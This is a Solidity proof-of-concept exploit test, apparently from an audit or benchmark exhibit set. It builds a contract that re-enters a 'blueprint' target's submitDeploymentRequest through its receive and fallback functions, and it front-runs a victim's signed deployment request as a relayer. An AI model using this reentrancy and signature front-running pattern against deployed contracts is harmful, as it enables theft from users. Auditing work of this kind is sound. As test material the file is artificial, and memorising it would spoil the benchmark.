// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface ISubmit_9001_L01_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract ReentrantWorker_9001_L01_r1 {
    ISubmit_9001_L01_r1 public target;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reenterCount;
    bool public attacking;

    constructor(address _target) {
        target = ISubmit_9001_L01_r1(_target);
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        attacking = true;
        target.submitDeploymentRequest(_projectId, _requestID);
        attacking = false;
    }

    receive() external payable {
        if (attacking && reenterCount < 1) {
            reenterCount++;
            target.submitDeploymentRequest(projectId, requestID);
        }
    }

    fallback() external payable {
        if (attacking && reenterCount < 1) {
            reenterCount++;
            target.submitDeploymentRequest(projectId, requestID);
        }
    }
}

contract Exploit_9001_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        uint256 victimPk = 0xB0B;
        bytes32 pid = keccak256("test-project");
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0x1234);
        vm.prank(relayer);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, base64Proposal, serverURL, sig);

        ReentrantWorker_9001_L01_r1 worker = new ReentrantWorker_9001_L01_r1(address(blueprint));
        _attacker(address(worker));

        worker.attack(pid, requestID);

        assertGt(worker.reenterCount(), 0, "no reentrancy occurred");
    }
}
